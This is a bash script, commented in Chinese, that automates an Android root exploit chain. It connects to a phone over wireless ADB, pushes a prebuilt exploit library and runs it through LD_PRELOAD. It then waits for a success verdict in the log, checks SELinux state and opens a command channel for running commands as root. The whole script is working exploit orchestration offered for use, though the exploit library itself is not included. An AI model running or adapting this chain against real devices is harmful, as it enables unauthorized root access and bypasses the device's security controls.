#!/usr/bin/env bash
# 一键：准备通道 → 跑链 → 校验 → 给出 root 用法
#
# 用法：
#   bash scripts/oneclick.sh            # 默认 p2（4 轮 + 命令通道）
#   PROFILE=p1 bash scripts/oneclick.sh # 只拿 root，不开通道
#
# 前置：手机已开无线调试（端口会自动扫描）；build/<profile>-a64.so 已构建
set -uo pipefail
DEV_ADDR=${DEV_ADDR:-192.168.1.3}
ADB_PORT=${ADB_PORT:-5039}
PROFILE=${PROFILE:-p2}
ROOT=$(cd "$(dirname "$0")/.." && pwd)
adb_() { adb -P "$ADB_PORT" "$@"; }

dev() {
  local d p
  d=$(adb_ devices | awk -v a="$DEV_ADDR" '$1 ~ a && $2=="device"{print $1; exit}')
  if [ -z "${d:-}" ]; then
    p=$(python3 "$ROOT/scripts/adbfind.py" "$DEV_ADDR" 2>/dev/null)
    [ -n "$p" ] && adb_ connect "$DEV_ADDR:$p" >/dev/null 2>&1
    d=$(adb_ devices | awk -v a="$DEV_ADDR" '$1 ~ a && $2=="device"{print $1; exit}')
  fi
  printf '%s' "$d"
}

SO="$ROOT/build/exploit/gl-$PROFILE-a64.so"
[ -f "$SO" ] || { echo "缺少 $SO；先跑 bash scripts/buildprof.sh $PROFILE"; exit 1; }

D=$(dev); [ -n "$D" ] || { echo "设备未连接（检查无线调试）"; exit 1; }
echo "device: $D   profile: $PROFILE"

# 1) 通道文件（shell 预建，见 HANDOFF §19.6）
case "$PROFILE" in
  p2|p3) bash "$ROOT/scripts/chan.sh" prep >/dev/null 2>&1 || true ;;
esac

# 2) 推 + 跑
adb_ -s "$D" push "$SO" "/data/local/tmp/$(basename "$SO")" >/dev/null || { echo "push 失败"; exit 1; }
adb_ -s "$D" shell "rm -f /data/local/tmp/gl-$PROFILE.log" >/dev/null 2>&1
echo "跑链中（约 20-40s）…"
adb_ -s "$D" shell "LD_PRELOAD=/data/local/tmp/$(basename "$SO") nohup /data/local/tmp/hold >/dev/null 2>&1 &" >/dev/null 2>&1

# 3) 等 VERDICT
for _ in $(seq 1 40); do
  sleep 2
  V=$(adb_ -s "$D" shell "grep -a VERDICT /data/local/tmp/gl-$PROFILE.log 2>/dev/null" 2>/dev/null)
  case "$V" in *VERDICT*) break;; esac
done
echo "${V:-未在日志里看到 VERDICT（可能已复位）}"

# 4) 校验
case "$PROFILE" in
  p2|p3)
    echo -n "通道自检: "
    bash "$ROOT/scripts/chan.sh" check 2>/dev/null | tr '\n' ' ' ; echo
    ;;
esac
adb_ -s "$D" shell 'getenforce' 2>/dev/null | sed 's/^/getenforce: /'
echo
echo "用法："
echo "  bash scripts/chan.sh send '/data/local/tmp/toybox id'"
echo "  bash scripts/chan.sh out"
echo "注意：root 只在本次 boot 有效；重启后重跑本脚本。不要 kill 进程（伪页悬垂），只重启。"
